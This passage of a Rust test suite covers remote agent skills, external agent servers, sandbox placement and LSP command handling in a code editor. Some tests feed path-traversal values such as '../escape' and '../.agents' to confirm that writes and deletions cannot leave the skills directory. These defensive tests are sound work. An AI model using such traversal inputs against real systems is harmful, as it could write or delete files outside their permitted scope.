            content: "new skill\n".into(),
        },
        cx,
    )
    .await
    .unwrap();
    assert_eq!(
        test.server_fs
            .load(&new_skill_dir.join("SKILL.md"))
            .await
            .unwrap()
            .replace("\r\n", "\n"),
        "new skill\n"
    );

    let copied_dir = test.project_root.join("copied");
    let copy_path = Arc::new(CopyPathTool::new(test.project.clone()));
    run_tool_allowing_skill_access(
        copy_path,
        CopyPathToolInput {
            source_path: format!("{skills_dir}/new-skill"),
            destination_path: copied_dir.to_string_lossy().into_owned(),
        },
        cx,
    )
    .await
    .unwrap();
    assert_eq!(
        test.server_fs
            .load(&copied_dir.join("SKILL.md"))
            .await
            .unwrap()
            .replace("\r\n", "\n"),
        "new skill\n"
    );

    let renamed_dir = test.skills_dir.join("renamed");
    let move_path = Arc::new(MovePathTool::new(test.project.clone()));
    run_tool_allowing_skill_access(
        move_path,
        MovePathToolInput {
            source_path: format!("{skills_dir}/new-skill"),
            destination_path: format!("{skills_dir}/renamed"),
        },
        cx,
    )
    .await
    .unwrap();
    assert!(!test.server_fs.is_dir(&new_skill_dir).await);
    assert!(test.server_fs.is_file(&renamed_dir.join("SKILL.md")).await);

    let delete_path = Arc::new(DeletePathTool::new(test.project.clone(), action_log));
    let (event_stream, mut events) = ToolCallEventStream::test();
    let task = cx.update(|cx| {
        delete_path.clone().run(
            ToolInput::resolved(DeletePathToolInput {
                path: format!("{skills_dir}/renamed"),
            }),
            event_stream,
            cx,
        )
    });
    cx.run_until_parked();
    assert!(
        test.server_fs.is_dir(&renamed_dir).await,
        "the skill must not be deleted before the user allows it"
    );
    allow_tool_call(&mut events).await;
    task.await.unwrap();
    assert!(!test.server_fs.is_dir(&renamed_dir).await);

    let (event_stream, _) = ToolCallEventStream::test();
    cx.update(|cx| {
        delete_path.run(
            ToolInput::resolved(DeletePathToolInput {
                path: skills_dir.to_string(),
            }),
            event_stream,
            cx,
        )
    })
    .await
    .expect_err("the skills directory itself can't be deleted");
    assert!(
        test.server_fs
            .is_dir(&test.skills_dir.join("remote-skill"))
            .await
    );
}

#[gpui::test]
async fn test_agent_write_tools_reach_remote_global_skill_files(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let test = RemoteSkillsTest::new(&["remote-skill"], cx, server_cx).await;
    run_write_tools_on_remote_global_skills(&test, "~/.agents/skills", cx).await;
}

#[gpui::test]
async fn test_always_allowed_tools_still_ask_before_touching_remote_global_skills(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let test = RemoteSkillsTest::new(&["remote-skill"], cx, server_cx).await;
    cx.update(|cx| {
        SettingsStore::update_global(cx, |store, cx| {
            store
                .set_user_settings(
                    r#"{ "agent": { "tool_permissions": { "default": "allow" } } }"#,
                    cx,
                )
                .unwrap();
        });
    });
    // Only the remote, which resolves `..`, can tell this is the skills dir.
    let skills_dir = test
        .skills_dir
        .parent()
        .unwrap()
        .join("other")
        .join("..")
        .join("skills");
    run_write_tools_on_remote_global_skills(&test, &skills_dir.to_string_lossy(), cx).await;
}

#[gpui::test]
async fn test_remote_global_skills_leave_the_index_when_their_agent_is_dropped(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let test = RemoteSkillsTest::new(&["remote-skill"], cx, server_cx).await;
    let project_id = test.project.entity_id();

    // A second agent that lists the project's skills without a session, as
    // the settings page's refresh does while an external agent is selected.
    let local_fs = test
        .project
        .read_with(cx, |project, _| project.fs().clone());
    let thread_store = cx.new(|cx| ThreadStore::new(cx));
    let agent = cx.update(|cx| NativeAgent::new(thread_store, Templates::new(), local_fs, cx));
    let connection = NativeAgentConnection(agent.clone());
    let RemoteSkillsTest {
        project,
        agent: session_agent,
        connection: session_connection,
        acp_thread,
        ..
    } = test;
    drop((session_agent, session_connection, acp_thread));
    cx.update(|cx| {
        cx.default_global::<SkillIndex>()
            .remote_global_skills
            .clear()
    });
    cx.update(|cx| connection.refresh_skills_for_project(project.clone(), cx));
    cx.run_until_parked();
    cx.update(|cx| {
        assert!(
            cx.global::<SkillIndex>()
                .remote_global_skills
                .contains_key(&project_id)
        );
    });

    drop((agent, connection));
    // Dropped entities are only freed when effects are next flushed.
    cx.update(|_| {});
    cx.run_until_parked();
    cx.update(|cx| {
        assert!(
            !cx.global::<SkillIndex>()
                .remote_global_skills
                .contains_key(&project_id),
            "a dropped agent's remote skills must leave the index"
        );
    });
}

#[gpui::test]
async fn test_create_and_trash_remote_global_skills(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    use fs::Fs as _;

    let test = RemoteSkillsTest::new(&[], cx, server_cx).await;
    assert!(test.global_skills(cx).is_empty());

    let create = |name: &str, cx: &mut TestAppContext| {
        cx.update(|cx| {
            agent::create_remote_global_skill(&test.project, name, "test skill", "body", false, cx)
        })
    };
    let skill_file_path = create("new-skill", cx).await.unwrap();
    assert_eq!(
        skill_file_path,
        test.skills_dir.join("new-skill").join("SKILL.md")
    );
    assert!(test.server_fs.is_file(&skill_file_path).await);
    test.refresh(cx);
    assert_eq!(test.global_skills(cx), ["new-skill"]);

    let error = create("new-skill", cx).await.unwrap_err();
    // The skill creator shows this message as is.
    assert!(
        error
            .to_string()
            .starts_with("A skill named \"new-skill\" already exists"),
        "got: {error:#}"
    );
    let error = create("../escape", cx).await.unwrap_err();
    assert!(
        !test
            .server_fs
            .is_dir(&paths::home_dir().join(".agents").join("escape"))
            .await,
        "an invalid name must not write outside the skills dir: {error:#}"
    );

    let client = test.project.read_with(cx, |project, cx| {
        project.remote_client().unwrap().read(cx).proto_client()
    });
    for directory_name in ["..", "../.agents", "new-skill/SKILL.md", ""] {
        client
            .request(proto::TrashGlobalSkill {
                project_id: proto::REMOTE_SERVER_PROJECT_ID,
                directory_name: directory_name.to_string(),
            })
            .await
            .expect_err("only a direct child of the skills dir can be trashed");
    }
    assert!(test.server_fs.is_file(&skill_file_path).await);

    cx.update(|cx| {
        agent::trash_remote_global_skill(&test.project, &test.skills_dir.join("new-skill"), cx)
    })
    .await
    .unwrap();
    assert!(
        !test
            .server_fs
            .is_dir(&test.skills_dir.join("new-skill"))
            .await
    );
    cx.run_until_parked();
    assert!(test.global_skills(cx).is_empty());
}

#[gpui::test]
async fn test_remote_external_agent_server(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(path!("/project"), json!({})).await;

    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/project"), true, cx)
        })
        .await
        .unwrap();
    let names = project.update(cx, |project, cx| {
        project
            .agent_server_store()
            .read(cx)
            .external_agents()
            .map(|name| name.to_string())
            .collect::<Vec<_>>()
    });
    pretty_assertions::assert_eq!(names, Vec::<String>::new());
    server_cx.update_global::<SettingsStore, _>(|settings_store, cx| {
        settings_store
            .set_server_settings(
                &json!({
                    "agent_servers": {
                        "foo": {
                            "type": "custom",
                            "command": "foo-cli",
                            "args": ["--flag"],
                            "env": {
                                "VAR": "val"
                            }
                        }
                    }
                })
                .to_string(),
                cx,
            )
            .unwrap();
    });
    server_cx.run_until_parked();
    cx.run_until_parked();
    let names = project.update(cx, |project, cx| {
        project
            .agent_server_store()
            .read(cx)
            .external_agents()
            .map(|name| name.to_string())
            .collect::<Vec<_>>()
    });
    pretty_assertions::assert_eq!(names, ["foo"]);
    let command = project
        .update(cx, |project, cx| {
            project.agent_server_store().update(cx, |store, cx| {
                store
                    .get_external_agent(&"foo".into())
                    .unwrap()
                    .get_command(
                        vec![],
                        HashMap::from_iter([("OTHER_VAR".into(), "other-val".into())]),
                        project::AgentLaunchTarget::Sandbox { wsl_distro: None },
                        &mut cx.to_async(),
                    )
            })
        })
        .await
        .unwrap()
        .command;
    assert_eq!(
        command,
        AgentServerCommand {
            path: "foo-cli".into(),
            args: vec!["--flag".into()],
            env: Some(HashMap::from_iter([
                ("NO_BROWSER".into(), "1".into()),
                ("VAR".into(), "val".into()),
                ("OTHER_VAR".into(), "other-val".into())
            ])),
            // The host's file system is a fake one here, so nothing is placed
            // on it for the sandbox.
            sandbox: None,
        }
    );
}

/// ADR-F101: an update the client's user agreed to reaches the host with the
/// start it is for, so that the host — whose install it is — installs the
/// registry's version; a start without one asks the host for nothing of the
/// kind.
#[gpui::test]
async fn test_remote_agent_update_is_agreed_to_on_the_host(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(path!("/project"), json!({})).await;

    let (project, headless_project) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/project"), true, cx)
        })
        .await
        .unwrap();
    server_cx.update_global::<SettingsStore, _>(|settings_store, cx| {
        settings_store
            .set_server_settings(
                &json!({
                    "agent_servers": {
                        "foo": { "type": "custom", "command": "foo-cli" }
                    }
                })
                .to_string(),
                cx,
            )
            .unwrap();
    });
    server_cx.run_until_parked();
    cx.run_until_parked();

    let agent_id = project::AgentId::new("foo");
    let start = |cx: &mut TestAppContext| {
        project.update(cx, |project, cx| {
            project.agent_server_store().update(cx, |store, cx| {
                store
                    .get_external_agent(&"foo".into())
                    .unwrap()
                    .get_command(
                        vec![],
                        HashMap::default(),
                        project::AgentLaunchTarget::Host,
                        &mut cx.to_async(),
                    )
            })
        })
    };
    let approved_on_host = |server_cx: &mut TestAppContext| {
        headless_project.read_with(server_cx, |headless_project, cx| {
            headless_project
                .agent_server_store
                .read(cx)
                .agent_update_approved(
                    &project::AgentId::new("foo"),
                    &project::agent_update::AgentInstallPlace::Host,
                )
        })
    };

    start(cx).await.unwrap();
    server_cx.run_until_parked();
    assert!(!approved_on_host(server_cx), "nothing was agreed to");

    project.update(cx, |project, cx| {
        project
            .agent_server_store()
            .read(cx)
            .approve_agent_update(&agent_id, project::agent_update::AgentInstallPlace::Host)
    });
    start(cx).await.unwrap();
    server_cx.run_until_parked();
    assert!(
        approved_on_host(server_cx),
        "the host was told with the start"
    );
    assert!(
        project.read_with(cx, |project, cx| !project
            .agent_server_store()
            .read(cx)
            .agent_update_approved(
                &agent_id,
                &project::agent_update::AgentInstallPlace::Host
            )),
        "the client's agreement went with that start"
    );
}

/// ADR-F88: the API key the client read from its credential store only fills
/// in what the host's own settings for the agent leave out: a key spelled out
/// there wins, as the agent's settings do on the client's own host. What else
/// the client adds still goes over the host's.
#[gpui::test]
async fn test_remote_agent_api_key_from_the_client_only_fills_in(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(path!("/project"), json!({})).await;

    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/project"), true, cx)
        })
        .await
        .unwrap();
    server_cx.update_global::<SettingsStore, _>(|settings_store, cx| {
        settings_store
            .set_server_settings(
                &json!({
                    "agent_servers": {
                        "with-key": {
                            "type": "custom",
                            "command": "with-key-cli",
                            "env": {
                                "ANTHROPIC_API_KEY": "sk-host",
                                "VAR": "host"
                            }
                        },
                        "without-key": {
                            "type": "custom",
                            "command": "without-key-cli"
                        }
                    }
                })
                .to_string(),
                cx,
            )
            .unwrap();
    });
    server_cx.run_until_parked();
    cx.run_until_parked();

    let env_of = |name: &'static str, cx: &mut TestAppContext| {
        project.update(cx, |project, cx| {
            project.agent_server_store().update(cx, |store, cx| {
                store.get_external_agent(&name.into()).unwrap().get_command(
                    vec![],
                    HashMap::from_iter([
                        ("ANTHROPIC_API_KEY".into(), "sk-client-stored".into()),
                        ("VAR".into(), "client".into()),
                    ]),
                    project::AgentLaunchTarget::Host,
                    &mut cx.to_async(),
                )
            })
        })
    };

    let env = env_of("with-key", cx).await.unwrap().command.env.unwrap();
    assert_eq!(
        env.get("ANTHROPIC_API_KEY").map(String::as_str),
        Some("sk-host"),
        "the host's own key wins"
    );
    assert_eq!(
        env.get("VAR").map(String::as_str),
        Some("client"),
        "the rest of what the client adds still goes over the host's"
    );

    let env = env_of("without-key", cx)
        .await
        .unwrap()
        .command
        .env
        .unwrap();
    assert_eq!(
        env.get("ANTHROPIC_API_KEY").map(String::as_str),
        Some("sk-client-stored"),
        "with none on the host, the client's stored key reaches the agent"
    );
}

/// ADR-F49 第 2a 段: on a real file system the host makes the agent's
/// per-project configuration folder and describes it to the client, which
/// takes it only as far as its own policy for the agent goes. A folder the
/// host cannot make safely comes back as the reason, so that the client can
/// refuse the start and offer one outside the sandbox (decision 19).
#[cfg(unix)]
#[gpui::test]
async fn test_remote_external_agent_sandbox_is_placed_on_the_host(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    use project::agent_sandbox::{AgentSandboxHosts, AgentSandboxState};

    cx.executor().allow_parking();
    server_cx.executor().allow_parking();
    let home = tempfile::tempdir().expect("a home for the test");
    let project_dir = tempfile::tempdir().expect("a project for the test");
    std::fs::write(project_dir.path().join("main.rs"), "fn main() {}\n").expect("a file");
    project::agent_sandbox::set_sandboxed_agents_home_for_test(Some(home.path().to_path_buf()));
    let _restore_home = util::defer(|| {
        project::agent_sandbox::set_sandboxed_agents_home_for_test(None);
    });

    let server_fs: Arc<dyn Fs> = fs::RealFs::new(None, server_cx.executor());
    let (project, _headless_project) = init_test_with_fs(server_fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(project_dir.path(), true, cx)
        })
        .await
        .unwrap();
    server_cx.update_global::<SettingsStore, _>(|settings_store, cx| {
        settings_store
            .set_server_settings(
                &json!({
                    "agent_servers": {
                        "foo": { "type": "custom", "command": "foo-cli" }
                    }
                })
                .to_string(),
                cx,
            )
            .unwrap();
    });
    server_cx.run_until_parked();
    cx.run_until_parked();

    let get_command = |cx: &mut TestAppContext| {
        project.update(cx, |project, cx| {
            project.agent_server_store().update(cx, |store, cx| {
                store
                    .get_external_agent(&"foo".into())
                    .unwrap()
                    .get_command(
                        vec![],
                        HashMap::default(),
                        project::AgentLaunchTarget::Sandbox { wsl_distro: None },
                        &mut cx.to_async(),
                    )
            })
        })
    };

    let command = get_command(cx).await.unwrap();
    let sandbox = command.command.sandbox.expect("the host placed the agent");
    let AgentSandboxState::Resolved { config_dir, hosts } = &sandbox.state else {
        panic!("expected the agent to be placed, got {:?}", sandbox.state);
    };
    assert!(
        config_dir.starts_with(
            home.path()
                .join(sandbox::SANDBOXED_AGENT_PROJECTS_HOME_RELATIVE)
        ),
        "{config_dir:?}"
    );
    assert_eq!(
        config_dir.file_name().and_then(|name| name.to_str()),
        Some("agent-foo"),
        "a custom agent gets its own folder"
    );
    assert!(config_dir.join("home").is_dir(), "its home is made for it");
    assert_eq!(
        sandbox.env.get("HOME").map(String::as_str),
        Some(config_dir.join("home").to_string_lossy().as_ref()),
        "the environment that confines it points into the folder"
    );
    assert_eq!(
        hosts,
        &AgentSandboxHosts::EditorAllowlist,
        "an agent with no profile of its own is capped by the IDE-wide allowlist"
    );

    // A level the host cannot open safely: the whole placement fails and the
    // client is told why.
    let projects = home
        .path()
        .join(sandbox::SANDBOXED_AGENT_PROJECTS_HOME_RELATIVE);
    std::fs::remove_dir_all(&projects).expect("the projects directory");
    std::os::unix::fs::symlink(project_dir.path(), &projects).expect("a link in its place");

    let command = get_command(cx).await.unwrap();
    let sandbox = command
        .command
        .sandbox
        .expect("the host reported why it could not");
    assert!(
        matches!(sandbox.state, AgentSandboxState::Unavailable { .. }),
        "expected a reason, got {:?}",
        sandbox.state
    );
}

#[cfg(not(windows))]
#[gpui::test]
async fn test_remote_external_agent_receives_env_over_stdin(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(path!("/project"), json!({})).await;
    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/project"), true, cx)
        })
        .await
        .unwrap();
    cx.executor().allow_parking();

    let output_dir = tempfile::tempdir().unwrap();
    let output_path = output_dir.path().join("launch");
    let args = stdio_launch_args(
        &output_path,
        r#"{"protocolVersion":1,"agentCapabilities":{},"authMethods":[]}"#,
    );
    server_cx.update_global(|settings_store: &mut SettingsStore, cx| {
        settings_store
            .set_server_settings(
                &json!({
                    "agent_servers": {
                        "foo": {
                            "type": "custom",
                            "command": "/bin/sh",
                            "args": args,
                            "env": { "AGENT_TOKEN": "agent-secret-sentinel" }
                        }
                    }
                })
                .to_string(),
                cx,
            )
            .unwrap();
    });
    server_cx.run_until_parked();
    cx.run_until_parked();

    let agent_server_store =
        project.read_with(cx, |project, _| project.agent_server_store().clone());
    let command = agent_server_store
        .update(cx, |store, cx| {
            store
                .get_external_agent(&"foo".into())
                .unwrap()
                .get_command(
                    vec![],
                    HashMap::default(),
                    project::AgentLaunchTarget::Host,
                    &mut cx.to_async(),
                )
        })
        .await
        .unwrap();
    let connection = agent_servers::AcpConnection::stdio(
        AgentId::new("foo"),
        project.clone(),
        command,
        agent_server_store.downgrade(),
        None,
        HashMap::default(),
        // The host launch is what carries the environment over stdin; the
        // sandboxed launch has its own tests.
        true,
        false,
        &mut cx.to_async(),
    )
    .await
    .unwrap();

    let (launched, first_message) = read_stdio_launch(&output_path);
    assert_eq!(launched.program, "/bin/sh");
    assert_eq!(launched.args, args);
    assert_eq!(
        launched.env,
        HashMap::from_iter([
            (String::from("NO_BROWSER"), String::from("1")),
            (
                String::from("AGENT_TOKEN"),
                String::from("agent-secret-sentinel")
            ),
        ])
    );
    assert_eq!(launched.working_dir.as_deref(), Some(path!("/project")));
    assert_eq!(first_message["method"], "initialize");
    drop(connection);
}

#[cfg(not(windows))]
#[gpui::test]
async fn test_remote_context_server_receives_env_over_stdin(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(path!("/project"), json!({})).await;
    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/project"), true, cx)
        })
        .await
        .unwrap();
    cx.executor().allow_parking();

    let store = project.read_with(cx, |project, _| project.context_server_store());
    let (status_tx, mut status_rx) = futures::channel::mpsc::unbounded();
    let _subscription = cx.update(|cx| {
        cx.subscribe(&store, move |_, event: &ServerStatusChangedEvent, _| {
            status_tx.unbounded_send(event.status.clone()).ok();
        })
    });

    let output_dir = tempfile::tempdir().unwrap();
    let output_path = output_dir.path().join("launch");
    let args = stdio_launch_args(
        &output_path,
        r#"{"protocolVersion":"2024-11-05","capabilities":{},"serverInfo":{"name":"test-server","version":"1.0.0"}}"#,
    );
    let settings = json!({
        "context_servers": {
            "mcp": {
                "source": "custom",
                "remote": true,
                "command": "/bin/sh",
                "args": args,
                "env": { "MCP_TOKEN": "mcp-secret-sentinel" }
            }
        }
    })
    .to_string();
    server_cx.update_global(|settings_store: &mut SettingsStore, cx| {
        settings_store.set_server_settings(&settings, cx).unwrap();
    });
    server_cx.run_until_parked();
    cx.run_until_parked();
    cx.update_global(|settings_store: &mut SettingsStore, cx| {
        settings_store.set_user_settings(&settings, cx).unwrap();
    });

    let statuses = async {
        let mut statuses = Vec::new();
        while let Some(status) = status_rx.next().await {
            let starting = status == ContextServerStatus::Starting;
            statuses.push(status);
            if !starting {
                break;
            }
        }
        statuses
    }
    .fuse();
    let timeout = cx
        .background_executor
        .timer(std::time::Duration::from_secs(30))
        .fuse();
    futures::pin_mut!(statuses, timeout);
    let statuses = futures::select! {
        statuses = statuses => statuses,
        _ = timeout => panic!("timed out waiting for the context server status"),
    };
    assert_eq!(
        statuses,
        [ContextServerStatus::Starting, ContextServerStatus::Running]
    );

    let (launched, first_message) = read_stdio_launch(&output_path);
    assert_eq!(launched.program, "/bin/sh");
    assert_eq!(launched.args, args);
    assert_eq!(
        launched.env,
        HashMap::from_iter([(
            String::from("MCP_TOKEN"),
            String::from("mcp-secret-sentinel")
        )])
    );
    // ADR-F42: a server from the user's settings does not start in the
    // project, over there either.
    assert_eq!(launched.working_dir, None);
    assert_eq!(first_message["method"], "initialize");
}

#[gpui::test]
async fn test_remote_apply_code_action_skips_unadvertised_command(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    cx.update(ProjectLaunchApprovals::approve_everything_for_tests);
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
                "src": {
                    "lib.rs": "fn one() -> usize { 1 }"
                }
            },
        }),
    )
    .await;

    let (project, headless) = init_test(&fs, cx, server_cx).await;

    fs.insert_tree(
        path!("/code/project1/.zed"),
        json!({
            "settings.json": r#"
          {
            "languages": {"Rust":{"language_servers":["rust-analyzer"]}},
            "lsp": {
              "rust-analyzer": {
                "binary": {
                  "path": "~/.cargo/bin/rust-analyzer"
                }
              }
            }
          }"#
        }),
    )
    .await;

    cx.update_entity(&project, |project, _| {
        project.languages().register_test_language(LanguageConfig {
            name: "Rust".into(),
            matcher: (LanguageMatcher {
                path_suffixes: vec!["rs".into()],
                ..Default::default()
            })
            .into(),
            ..Default::default()
        });
        project.languages().register_fake_lsp_adapter(
            "Rust",
            FakeLspAdapter {
                name: "rust-analyzer",
                ..Default::default()
            },
        )
    });

    // Register the fake LSP with an empty execute_command_provider and a handler that panics
    // if it is ever reached: commands not advertised by the server must be rejected by
    // `apply_code_action` before dispatching to the language server.
    let mut fake_lsp = server_cx.update(|cx| {
        headless.read(cx).languages.register_fake_lsp_server(
            LanguageServerName("rust-analyzer".into()),
            lsp::ServerCapabilities {
                execute_command_provider: Some(lsp::ExecuteCommandOptions {
                    commands: Vec::new(),
                    ..Default::default()
                }),
                ..Default::default()
            },
            Some(Box::new(|fake| {
                fake.set_request_handler::<lsp::request::ExecuteCommand, _, _>(
                    |params, _| async move {
                        panic!(
                            "Unadvertised command {} must not reach the language server",
                            params.command
                        );
                    },
                );
            })),
        )
    });

    cx.run_until_parked();

    let worktree_id = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap()
        .0
        .read_with(cx, |worktree, _| worktree.id());

    cx.run_until_parked();

    let (buffer, _handle) = project
        .update(cx, |project, cx| {
            project.open_buffer_with_lsp((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();

    cx.run_until_parked();

    let _fake_lsp = fake_lsp.next().await.unwrap();

    let server_id = server_cx.read(|cx| {
        *headless
            .read(cx)
            .lsp_store
            .read(cx)
            .as_local()
            .unwrap()
            .language_servers
            .keys()
            .next()
            .unwrap()
    });
    let buffer_id = cx.read(|cx| buffer.read(cx).remote_id());

    let action = project::CodeAction {
        server_id,
        range: language::Anchor::min_min_range_for_buffer(buffer_id),
        lsp_action: project::LspAction::Command(lsp::Command {
            title: "\u{25b6}\u{fe0e} Run Tests".into(),
            command: "rust-analyzer.runSingle".into(),
            arguments: Some(vec![json!({"label": "test-mod tests"})]),
        }),
        resolved: true,
    };

    let transaction = project
        .update(cx, |project, cx| {
            project.apply_code_action(buffer.clone(), action, true, cx)
        })
        .await
        .expect("Unadvertised command must not be forwarded to executeCommand");
    assert_eq!(transaction.0.len(), 0);
}

#[gpui::test]
async fn test_remote_lsp_show_document(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "src": {
                    "lib.rs": "fn one() -> usize { 1 }",
                    "other.rs": "fn two() -> usize { 2 }"
                }
            },
        }),
    )
    .await;

    let (project, headless) = init_test(&fs, cx, server_cx).await;

    cx.update_entity(&project, |project, _| {
        project.languages().register_test_language(LanguageConfig {
            name: "Rust".into(),
            matcher: (LanguageMatcher {
                path_suffixes: vec!["rs".into()],
                ..LanguageMatcher::default()
            })
            .into(),
            ..LanguageConfig::default()
        });
        project.languages().register_fake_lsp_adapter(
            "Rust",
            FakeLspAdapter {
                name: "rust-analyzer",
                ..FakeLspAdapter::default()
            },
        )
    });

    let mut fake_lsp = server_cx.update(|cx| {
        headless.read(cx).languages.register_fake_lsp_server(
            LanguageServerName("rust-analyzer".into()),
            lsp::ServerCapabilities::default(),
            None,
        )
    });

    cx.run_until_parked();

    let worktree_id = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap()
        .0
        .read_with(cx, |worktree, _| worktree.id());

    cx.run_until_parked();

    let (_buffer, _handle) = project
        .update(cx, |project, cx| {
            project.open_buffer_with_lsp((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();

    cx.run_until_parked();

    let fake_lsp = fake_lsp.next().await.unwrap();

    let shown_uri = lsp::Uri::from_file_path(path!("/code/project1/src/other.rs")).unwrap();
    let shown_selection = lsp::Range::new(lsp::Position::new(0, 3), lsp::Position::new(0, 6));
    let handled_requests = Arc::new(AtomicUsize::new(0));
    cx.update({
        let project = project.clone();
        let shown_uri = shown_uri.clone();
        let handled_requests = handled_requests.clone();
        move |cx| {
            cx.subscribe(&project, move |_, event, _| {
                if let project::Event::LanguageServerShowDocument(request) = event {
                    assert_eq!(request.uri, shown_uri);
                    assert_eq!(request.selection, Some(shown_selection));
                    assert_eq!((request.external, request.take_focus), (false, true));
                    // The client names the server when asking the user
                    // before opening an address.
                    assert_eq!(request.lsp_name, "rust-analyzer");
                    handled_requests.fetch_add(1, Ordering::Release);
                    request.clone().respond(true);
                }
            })
            .detach();
        }
    });

    let response = fake_lsp
        .request::<lsp::request::ShowDocument>(
            lsp::ShowDocumentParams {
                uri: shown_uri,
                external: None,
                take_focus: Some(true),
                selection: Some(shown_selection),
            },
            DEFAULT_LSP_REQUEST_TIMEOUT,
        )
        .await
        .into_response()
        .expect("show document request should not error");
    assert_eq!(response, lsp::ShowDocumentResult { success: true });
    assert_eq!(handled_requests.load(Ordering::Acquire), 1);
}

#[gpui::test]
async fn test_remote_execute_lsp_command(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "src": {
                    "lib.rs": "fn one() -> usize { 1 }"
                }
            },
        }),
    )
    .await;

    let (project, headless) = init_test(&fs, cx, server_cx).await;

    cx.update_entity(&project, |project, _| {
        project.languages().register_test_language(LanguageConfig {
            name: "Rust".into(),
            matcher: (LanguageMatcher {
                path_suffixes: vec!["rs".into()],
                ..LanguageMatcher::default()
            })
            .into(),
            ..LanguageConfig::default()
        });
        project.languages().register_fake_lsp_adapter(
            "Rust",
            FakeLspAdapter {
                name: "rust-analyzer",
                ..FakeLspAdapter::default()
            },
        )
    });

    let mut fake_lsp = server_cx.update(|cx| {
        headless.read(cx).languages.register_fake_lsp_server(
            LanguageServerName("rust-analyzer".into()),
            lsp::ServerCapabilities {
                execute_command_provider: Some(lsp::ExecuteCommandOptions {
                    commands: vec!["the-command".to_string()],
                    ..lsp::ExecuteCommandOptions::default()
                }),
                ..lsp::ServerCapabilities::default()
            },
            Some(Box::new(|fake| {
                fake.set_request_handler::<lsp::request::ExecuteCommand, _, _>(
                    |params, _| async move {
                        assert_eq!(params.command, "the-command");
                        assert_eq!(params.arguments, vec![json!("foo"), json!(42)]);
                        Ok(Some(json!({"answer": 3})))
                    },
                );
            })),
        )
    });

    cx.run_until_parked();

    let worktree_id = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap()
        .0
        .read_with(cx, |worktree, _| worktree.id());

    cx.run_until_parked();

    let (_buffer, _handle) = project
        .update(cx, |project, cx| {
            project.open_buffer_with_lsp((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();

    cx.run_until_parked();

    let _fake_lsp = fake_lsp.next().await.unwrap();

    let server_id = cx.read(|cx| {
        project
            .read(cx)
            .language_server_statuses(cx)
            .next()
            .expect("a language server should be running")
            .0
    });

    let result = project
        .update(cx, |project, cx| {
            project.lsp_store().update(cx, |lsp_store, cx| {
                lsp_store.execute_lsp_command(
                    server_id,
                    "the-command".to_string(),
                    vec![json!("foo"), json!(42)],
                    cx,
                )
            })
        })
        .await
        .expect("executing an advertised command should succeed");
    assert_eq!(result, Some(json!({"answer": 3})));

    let unadvertised = project
        .update(cx, |project, cx| {
            project.lsp_store().update(cx, |lsp_store, cx| {
                lsp_store.execute_lsp_command(
                    server_id,
                    "unadvertised-command".to_string(),
                    Vec::new(),
                    cx,
                )
            })
        })
        .await;
    assert_eq!(
        unadvertised
            .err()
            .map(|error| format!("{error:#}").contains("not advertised")),
        Some(true),
        "unadvertised commands should be rejected"
    );
}

#[gpui::test]
async fn test_remote_restore_unstaged_hunk_clears_diff(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    cx.update(|cx| {
        let settings_store = SettingsStore::test(cx);
        cx.set_global(settings_store);
        theme_settings::init(theme::LoadThemes::JustBase, cx);
        release_channel::init(semver::Version::new(0, 0, 0), cx);
        editor::init(cx);
    });

    use editor::Editor;
    use gpui::VisualContext;

    let base_text = "
        fn one() -> usize {
            1
        }
    "
    .unindent();
    let modified_text = "
        fn one() -> usize {
            100
        }
    "
    .unindent();

    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "src": {
                    "lib.rs": modified_text
                },
            },
        }),
    )
    .await;
    fs.set_index_for_repo(
        Path::new(path!("/code/project1/.git")),
        &[("src/lib.rs", base_text.clone())],
    );
    fs.set_head_for_repo(
        Path::new(path!("/code/project1/.git")),
